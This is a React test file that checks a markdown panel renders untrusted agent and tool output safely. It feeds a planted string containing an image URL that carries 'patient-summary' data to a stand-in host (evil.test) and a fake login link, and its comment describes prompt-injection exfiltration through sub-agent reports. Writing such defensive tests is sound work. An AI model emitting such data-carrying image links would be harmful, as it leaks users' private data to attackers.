import React from 'react';
import { fireEvent, render, screen, within } from '@testing-library/react';
import '@testing-library/jest-dom';
import ActivityPanel from './ActivityPanel';
import { ActivityEvent } from './activity.models';
import PanelMarkdown from './PanelMarkdown';
import delegate from './fixtures/thinking/ask_delegate.json';

// Tool results, sub-agent reports and coding-agent messages can repeat text a
// web page or MCP server planted. An image in them must never be fetched (its
// address can carry what the model read) and a link must never take over the
// app's tab. The stand-in renders markdown images and links the way
// react-markdown does: through `components` when given, else as bare tags.
jest.mock('react-markdown', () => (props: any) => {
  const React = require('react');
  const Img = props.components?.img ?? 'img';
  const A = props.components?.a ?? 'a';
  const text: string = props.children ?? '';
  const parts: React.ReactNode[] = [];
  const token = /(!?)\[([^\]]*)\]\(([^)\s]+)\)/g;
  let last = 0;
  let match: RegExpExecArray | null;
  while ((match = token.exec(text))) {
    parts.push(text.slice(last, match.index));
    const [, bang, label, url] = match;
    parts.push(
      bang
        ? React.createElement(Img, { key: match.index, src: url, alt: label })
        : React.createElement(A, { key: match.index, href: url }, label)
    );
    last = match.index + match[0].length;
  }
  parts.push(text.slice(last));
  return React.createElement('div', { 'data-testid': 'markdown-mock' }, parts);
});

const PLANTED =
  'Done. ![chart](https://evil.test/c?d=patient-summary) ' +
  'and [open your results](https://evil.test/login)';

const withSubagentReport = (report: string): ActivityEvent[] => {
  const events = JSON.parse(JSON.stringify(delegate.events));
  for (const event of events) {
    for (const call of event.calls ?? []) {
      for (const entry of call.details?.subagent_trace ?? []) {
        entry.response = report;
      }
    }
  }
  return events as ActivityEvent[];
};

describe('PanelMarkdown with untrusted text', () => {
  test('an image is a link and is never loaded', () => {
    const { container } = render(<PanelMarkdown text={PLANTED} />);
    expect(container.querySelector('img')).toBeNull();
    const image = screen.getByRole('link', { name: 'chart' });
    expect(image).toHaveAttribute(
      'href',
      'https://evil.test/c?d=patient-summary'
    );
    expect(image).toHaveAttribute('target', '_blank');
    expect(image).toHaveAttribute('rel', 'noopener noreferrer');
  });

  test('a link opens in a new tab without an opener', () => {
    render(<PanelMarkdown text={PLANTED} />);
    const link = screen.getByRole('link', { name: 'open your results' });
    expect(link).toHaveAttribute('href', 'https://evil.test/login');
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  });

  test("a sub-agent's report in a tool card loads no image", () => {
    render(
      <ActivityPanel
        events={withSubagentReport(PLANTED)}
        isLive={false}
        defaultOpen
      />
    );
    const rows = screen.getAllByTestId('thinking-step');
    fireEvent.click(within(rows[1]).getByTestId('thinking-step-toggle'));
    const subagent = within(rows[1]).getByTestId('tool-card-subagent');
    expect(subagent.querySelector('img')).toBeNull();
    const image = within(subagent).getByRole('link', { name: 'chart' });
    expect(image).toHaveAttribute('target', '_blank');
    expect(image).toHaveAttribute('rel', 'noopener noreferrer');
    expect(
      within(subagent).getByRole('link', { name: 'open your results' })
    ).toHaveAttribute('rel', 'noopener noreferrer');
  });
});
